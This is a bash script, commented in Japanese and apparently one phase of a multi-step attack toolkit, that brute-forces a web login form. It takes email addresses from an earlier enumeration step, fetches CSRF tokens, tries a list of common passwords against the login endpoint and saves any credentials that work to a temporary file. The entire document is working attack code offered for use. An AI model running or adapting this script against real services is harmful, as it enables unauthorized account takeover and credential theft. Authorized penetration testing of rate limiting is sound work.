#!/bin/bash
# フェーズ2: ログインブルートフォース
# レート制限がないことを利用して一般的なパスワードを試行

source "$(dirname "$0")/common.sh"

log "=== ログインブルートフォース ==="

# 列挙で取得したユーザーリスト、なければデフォルト
if [ -f /tmp/found_users.txt ]; then
    EMAILS=$(cut -d: -f2 /tmp/found_users.txt | grep -v '^$')
else
    EMAILS="user1@example.com
user2@example.com
admin@example.com
backup_admin@example.com"
fi

# よく使われるパスワードリスト
PASSWORDS=(
    "password"
    "password123"
    "123456"
    "admin"
    "admin123"
    "letmein"
    "qwerty"
    "welcome"
    "Password1"
    "P@ssw0rd"
)

FOUND_CREDS=()

for EMAIL in $EMAILS; do
    log "試行中: $EMAIL"
    for PASS in "${PASSWORDS[@]}"; do
        # CSRFトークン取得
        CSRF=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/login" \
            | grep -oP 'name="_token" value="\K[^"]+' | head -1)

        STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            -X POST "$BASE_URL/login" \
            -d "email=${EMAIL}&password=${PASS}&_token=${CSRF}" \
            -L)

        if [ "$STATUS" = "200" ]; then
            # ダッシュボードへのリダイレクト後のレスポンスを確認
            BODY=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/dashboard")
            if echo "$BODY" | grep -q "ダッシュボード\|dashboard\|logout"; then
                ok "認証成功: $EMAIL / $PASS"
                FOUND_CREDS+=("$EMAIL:$PASS")
                rm -f "$COOKIE_JAR"
                break
            fi
        fi
        sleep 0.2
    done
done

log "ブルートフォース完了"
if [ ${#FOUND_CREDS[@]} -gt 0 ]; then
    ok "取得した認証情報:"
    for c in "${FOUND_CREDS[@]}"; do echo "  $c"; done
    printf '%s\n' "${FOUND_CREDS[@]}" > /tmp/found_creds.txt
    ok "認証情報を /tmp/found_creds.txt に保存"
else
    warn "認証情報の取得に失敗"
fi
